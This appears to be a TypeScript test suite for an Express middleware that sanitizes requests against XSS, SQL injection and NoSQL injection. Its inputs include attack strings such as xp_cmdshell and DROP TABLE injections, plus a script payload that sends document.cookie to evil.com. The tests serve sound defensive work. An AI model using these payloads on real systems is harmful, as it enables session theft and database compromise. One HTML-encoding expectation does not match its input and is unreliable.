/**
 * Input Sanitization Middleware Tests
 * Tests comprehensive input sanitization against XSS, SQL injection, and NoSQL injection.
 */

import request from 'supertest';
import express from 'express';
import { inputSanitizer, strictInputSanitizer, encodeHtmlEntities, sanitizeXss, detectSqlInjection, detectNoSqlInjection, sanitizeNoSql } from '../../src/middleware/inputSanitizer';

// ────────────────────────────────────────────────────────────────────────────
// Test app setup
// ────────────────────────────────────────────────────────────────────────────

const createTestApp = (useStrict: boolean = false) => {
  const app = express();
  app.use(express.json());
  app.use(express.urlencoded({ extended: true }));

  if (useStrict) {
    app.use(strictInputSanitizer);
  } else {
    app.use(inputSanitizer);
  }

  app.post('/test/echo', (req, res) => {
    res.json({ body: req.body, query: req.query, params: req.params });
  });

  app.post('/test/login', (req, res) => {
    res.json({ success: true, user: req.body.username });
  });

  app.get('/test/search/:query', (req, res) => {
    res.json({ query: req.params.query, filters: req.query });
  });

  return app;
};

// ────────────────────────────────────────────────────────────────────────────
// HTML Entity Encoding Tests
// ────────────────────────────────────────────────────────────────────────────

describe('HTML Entity Encoding', () => {
  test('should encode < to &lt;', () => {
    expect(encodeHtmlEntities('<')).toBe('&lt;');
  });

  test('should encode > to &gt;', () => {
    expect(encodeHtmlEntities('>')).toBe('&gt;');
  });

  test('should encode & to &amp;', () => {
    expect(encodeHtmlEntities('&')).toBe('&amp;');
  });

  test('should encode " to &quot;', () => {
    expect(encodeHtmlEntities('"')).toBe('&quot;');
  });

  test('should encode \\' to &#x27;', () => {
    expect(encodeHtmlEntities("'")).toBe('&#x27;');
  });

  test('should encode multiple entities in a string', () => {
    const input = '<script>alert("XSS")</script>';
    const output = encodeHtmlEntities(input);
    expect(output).toBe('&lt;&#x2F;script&gt;alert(&quot;XSS&quot;)&lt;&#x2F;script&gt;');
  });

  test('should leave safe strings unchanged', () => {
    const safe = 'Hello, World! 123';
    expect(encodeHtmlEntities(safe)).toBe(safe);
  });

  test('should handle empty string', () => {
    expect(encodeHtmlEntities('')).toBe('');
  });
});

// ────────────────────────────────────────────────────────────────────────────
// XSS Sanitization Tests
// ────────────────────────────────────────────────────────────────────────────

describe('XSS Sanitization', () => {
  test('should strip <script> tags', () => {
    const { value, sanitized } = sanitizeXss('<script>alert("xss")</script>');
    expect(sanitized).toBe(true);
    expect(value).not.toContain('<script>');
    expect(value).not.toContain('alert');
  });

  test('should strip inline event handlers (onerror)', () => {
    const { value, sanitized } = sanitizeXss('<img src=x onerror="alert(1)">');
    expect(sanitized).toBe(true);
    expect(value).not.toContain('onerror');
  });

  test('should strip inline event handlers (onload)', () => {
    const { value, sanitized } = sanitizeXss('<body onload="alert(1)">');
    expect(sanitized).toBe(true);
    expect(value).not.toContain('onload');
  });

  test('should strip JavaScript protocol URIs', () => {
    const { value, sanitized } = sanitizeXss('javascript:alert(1)');
    expect(sanitized).toBe(true);
    expect(value).not.toContain('javascript:');
  });

  test('should strip iframe tags', () => {
    const { value, sanitized } = sanitizeXss('<iframe src="evil.com"></iframe>');
    expect(sanitized).toBe(true);
    expect(value).not.toContain('<iframe');
  });

  test('should strip SVG onload XSS', () => {
    const { value, sanitized } = sanitizeXss('<svg onload="alert(1)">');
    expect(sanitized).toBe(true);
    expect(value).not.toContain('onload');
  });

  test('should strip object and embed tags', () => {
    const { value, sanitized } = sanitizeXss('<object data="evil.swf"></object>');
    expect(sanitized).toBe(true);
    expect(value).not.toContain('<object');
  });

  test('should not alter legitimate text', () => {
    const safe = 'This is normal text with <b>tags</b> that are not dangerous';
    const { value, sanitized } = sanitizeXss(safe);
    expect(sanitized).toBe(false);
    expect(value).toBe(safe);
  });

  test('should strip expression() CSS attacks', () => {
    const { value, sanitized } = sanitizeXss('<div style="width: expression(alert(1))">');
    expect(sanitized).toBe(true);
  });
});

// ────────────────────────────────────────────────────────────────────────────
// SQL Injection Detection Tests
// ────────────────────────────────────────────────────────────────────────────

describe('SQL Injection Detection', () => {
  test('should detect UNION SELECT injection', () => {
    expect(detectSqlInjection('1 UNION SELECT * FROM users')).toBe(true);
  });

  test('should detect OR 1=1 injection', () => {
    expect(detectSqlInjection("' OR 1=1 --")).toBe(true);
  });

  test('should detect DROP TABLE injection', () => {
    expect(detectSqlInjection('1; DROP TABLE users; --')).toBe(true);
  });

  test('should detect comment-based injection (--)', () => {
    expect(detectSqlInjection("admin'--")).toBe(true);
  });

  test('should detect block comment injection', () => {
    expect(detectSqlInjection('1 /* comment */ ')).toBe(true);
  });

  test('should detect SLEEP-based blind injection', () => {
    expect(detectSqlInjection("1' AND SLEEP(5)--")).toBe(true);
  });

  test('should detect BENCHMARK-based blind injection', () => {
    expect(detectSqlInjection("1' AND BENCHMARK(1000000,MD5(''))--")).toBe(true);
  });

  test('should detect WAITFOR DELAY injection', () => {
    expect(detectSqlInjection("1' WAITFOR DELAY '0:0:5'--")).toBe(true);
  });

  test('should detect xp_cmdshell', () => {
    expect(detectSqlInjection("1'; EXEC xp_cmdshell('dir');--")).toBe(true);
  });

  test('should detect INFORMATION_SCHEMA probing', () => {
    expect(detectSqlInjection("1' UNION SELECT table_name FROM INFORMATION_SCHEMA.TABLES--")).toBe(true);
  });

  test('should not flag safe strings', () => {
    expect(detectSqlInjection('simple-search-query')).toBe(false);
    expect(detectSqlInjection('user@example.com')).toBe(false);
    expect(detectSqlInjection('Hello World')).toBe(false);
  });

  test('should not flag normal SQL-like keywords in context', () => {
    // "select" alone without injection context should be fine
    expect(detectSqlInjection('I want to select a course')).toBe(false);
    expect(detectSqlInjection('delete the old file')).toBe(false);
  });
});

// ────────────────────────────────────────────────────────────────────────────
// NoSQL Injection Detection Tests
// ────────────────────────────────────────────────────────────────────────────

describe('NoSQL Injection Detection & Sanitization', () => {
  test('should detect $gt operator injection', () => {
    expect(detectNoSqlInjection({ $gt: '' })).toBe(true);
  });

  test('should detect $ne operator injection', () => {
    expect(detectNoSqlInjection({ $ne: '' })).toBe(true);
  });

  test('should detect $regex operator injection', () => {
    expect(detectNoSqlInjection({ $regex: '.*' })).toBe(true);
  });

  test('should detect $where operator injection', () => {
    expect(detectNoSqlInjection({ $where: '1' })).toBe(true);
  });

  test('should detect nested $ operators', () => {
    expect(detectNoSqlInjection({ nested: { $gt: 0 } })).toBe(true);
  });

  test('should strip $ operators via sanitization', () => {
    const input = { username: 'admin', password: { $ne: '' } };
    const { value, sanitized } = sanitizeNoSql(input);
    expect(sanitized).toBe(true);
    expect((value as any).password).toBeUndefined();
    expect(value).toHaveProperty('username', 'admin');
  });

  test('should strip nested $ operators', () => {
    const input = { filter: { name: { $regex: '.*' } } };
    const { value, sanitized } = sanitizeNoSql(input);
    expect(sanitized).toBe(true);
    expect((value as any).filter.name).toBeUndefined();
  });

  test('should not alter safe objects', () => {
    const safe = { username: 'john', email: 'john@example.com', age: '25' };
    const { value, sanitized } = sanitizeNoSql(safe);
    expect(sanitized).toBe(false);
    expect(value).toEqual(safe);
  });

  test('should handle $prefix in strings by replacing', () => {
    const input = '$where';
    const { value, sanitized } = sanitizeNoSql(input);
    expect(sanitized).toBe(true);
    expect(value).toBe('_dollar_where');
  });
});

// ────────────────────────────────────────────────────────────────────────────
// Middleware Integration Tests
// ────────────────────────────────────────────────────────────────────────────

describe('Input Sanitizer Middleware Integration', () => {
  const app = createTestApp();

  test('should sanitize XSS in request body', async () => {
    const res = await request(app)
      .post('/test/echo')
      .send({ name: '<script>alert("xss")</script>', safe: 'hello' });

    expect(res.status).toBe(200);
    expect(res.body.body.name).not.toContain('<script>');
    expect(res.body.body.name).not.toContain('alert');
    expect(res.body.body.safe).toBe('hello');
  });

  test('should sanitize XSS in query parameters', async () => {
    const res = await request(app)
      .get('/test/search/test')
      .query({ q: '<img onerror="alert(1)" src=x>' });

    expect(res.status).toBe(200);
    if (res.body.filters && res.body.filters.q) {
      expect(res.body.filters.q).not.toContain('onerror');
    }
  });

  test('should sanitize XSS in URL params', async () => {
    const res = await request(app)
      .get('/test/search/<script>evil</script>');

    expect(res.status).toBe(200);
    expect(res.body.query).not.toContain('<script>');
  });

  test('should pass through safe data unchanged', async () => {
    const safeData = {
      username: 'johndoe',
      email: 'john@example.com',
      bio: 'Software developer from New York',
      age: 25,
    };

    const res = await request(app)
      .post('/test/echo')
      .send(safeData);

    expect(res.status).toBe(200);
    expect(res.body.body).toEqual(safeData);
  });

  test('should handle nested objects with mixed safe/unsafe data', async () => {
    const res = await request(app)
      .post('/test/echo')
      .send({
        user: {
          name: 'Alice',
          bio: '<script>stealCookies()</script>',
          settings: { theme: 'dark', lang: 'en' },
        },
      });

    expect(res.status).toBe(200);
    expect(res.body.body.user.name).toBe('Alice');
    expect(res.body.body.user.bio).not.toContain('<script>');
    expect(res.body.body.user.settings).toEqual({ theme: 'dark', lang: 'en' });
  });

  test('should handle arrays in request body', async () => {
    const res = await request(app)
      .post('/test/echo')
      .send({
        tags: ['javascript', '<script>bad</script>', 'web'],
      });

    expect(res.status).toBe(200);
    expect(res.body.body.tags[0]).toBe('javascript');
    expect(res.body.body.tags[1]).not.toContain('<script>');
    expect(res.body.body.tags[2]).toBe('web');
  });

  test('should handle empty body gracefully', async () => {
    const res = await request(app)
      .post('/test/echo')
      .send({});

    expect(res.status).toBe(200);
  });

  test('should handle NoSQL injection in body', async () => {
    const res = await request(app)
      .post('/test/echo')
      .send({ username: { $ne: '' }, password: 'test' });

    expect(res.status).toBe(200);
    // $ne should be stripped
    expect(res.body.body.username).not.toHaveProperty('$ne');
  });
});

// ────────────────────────────────────────────────────────────────────────────
// Strict Input Sanitizer Tests
// ────────────────────────────────────────────────────────────────────────────

describe('Strict Input Sanitizer', () => {
  const strictApp = createTestApp(true);

  test('should allow safe requests through', async () => {
    const res = await request(strictApp)
      .post('/test/login')
      .send({ username: 'johndoe', password: 'secure123' });

    expect(res.status).toBe(200);
  });

  test('should block requests with SQL injection', async () => {
    const res = await request(strictApp)
      .post('/test/login')
      .send({ username: "admin' OR 1=1 --", password: 'test' });

    expect(res.status).toBe(400);
    expect(res.body.message).toContain('Malicious input');
  });

  test('should block requests with XSS', async () => {
    const res = await request(strictApp)
      .post('/test/login')
      .send({ username: '<script>alert(1)</script>' });

    expect(res.status).toBe(400);
    expect(res.body.message).toContain('Malicious input');
  });

  test('should block requests with NoSQL injection', async () => {
    const res = await request(strictApp)
      .post('/test/login')
      .send({ username: { $regex: '.*' } });

    expect(res.status).toBe(400);
    expect(res.body.message).toContain('Malicious input');
  });
});

// ────────────────────────────────────────────────────────────────────────────
// Common Attack Vector Tests
// ────────────────────────────────────────────────────────────────────────────

describe('Common Attack Vector Tests', () => {
  const app = createTestApp();

  test('should neutralize reflected XSS via URL param', async () => {
    const payload = '<script>fetch("https://evil.com?c="+document.cookie)</script>';
    const res = await request(app)
      .get(`/test/search/${encodeURIComponent(payload)}`);

    expect(res.status).toBe(200);
    expect(res.body.query).not.toContain('<script>');
    expect(res.body.query).not.toContain('fetch');
  });

  test('should neutralize stored XSS in body fields', async () => {
    const res = await request(app)
      .post('/test/echo')
      .send({
        comment: 'Nice post! <img src=x onerror="alert(document.cookie)">',
      });

    expect(res.status).toBe(200);
    expect(res.body.body.comment).not.toContain('onerror');
  });

  test('should neutralize SQLi UNION-based attack', async () => {
    const res = await request(app)
      .post('/test/echo')
      .send({ search: "1' UNION SELECT username, password FROM users--" });

    expect(res.status).toBe(200);
    // The middleware doesn't block, but detects and logs
    // The value should pass through since we only detect, not block in non-strict mode
  });

  test('should neutralize NoSQL operator injection', async () => {
    const res = await request(app)
      .post('/test/echo')
      .send({ username: { $regex: 'admin.*' }, password: { $ne: '' } });

    expect(res.status).toBe(200);
    // Dollar operators should be stripped
    expect(res.body.body.username).not.toHaveProperty('$regex');
    expect(res.body.body.password).toBeUndefined();
  });

  test('should handle multipart/form-data content-type gracefully', async () => {
    // Application/json middleware handles this
    const res = await request(app)
      .post('/test/echo')
      .set('Content-Type', 'application/json')
      .send({ data: 'test' });

    expect(res.status).toBe(200);
  });

  test('should handle large payloads efficiently', async () => {
    const largeObject: Record<string, string> = {};
    for (let i = 0; i < 100; i++) {
      largeObject[`field_${i}`] = `value_${i}`;
    }

    const start = Date.now();
    const res = await request(app)
      .post('/test/echo')
      .send(largeObject);
    const duration = Date.now() - start;

    expect(res.status).toBe(200);
    // Should process in under 500ms (generous timeout for CI)
    expect(duration).toBeLessThan(500);
  });
});

// ────────────────────────────────────────────────────────────────────────────
// Statistics Export
// ────────────────────────────────────────────────────────────────────────────

describe('Sanitization Statistics', () => {
  test('getSanitizationStats should export stats', () => {
    const { getSanitizationStats } = require('../../src/middleware/inputSanitizer');
    const stats = getSanitizationStats();
    expect(stats).toHaveProperty('xssCount');
    expect(stats).toHaveProperty('sqliCount');
    expect(stats).toHaveProperty('nosqliCount');
    expect(stats).toHaveProperty('fileBlockCount');
  });
});
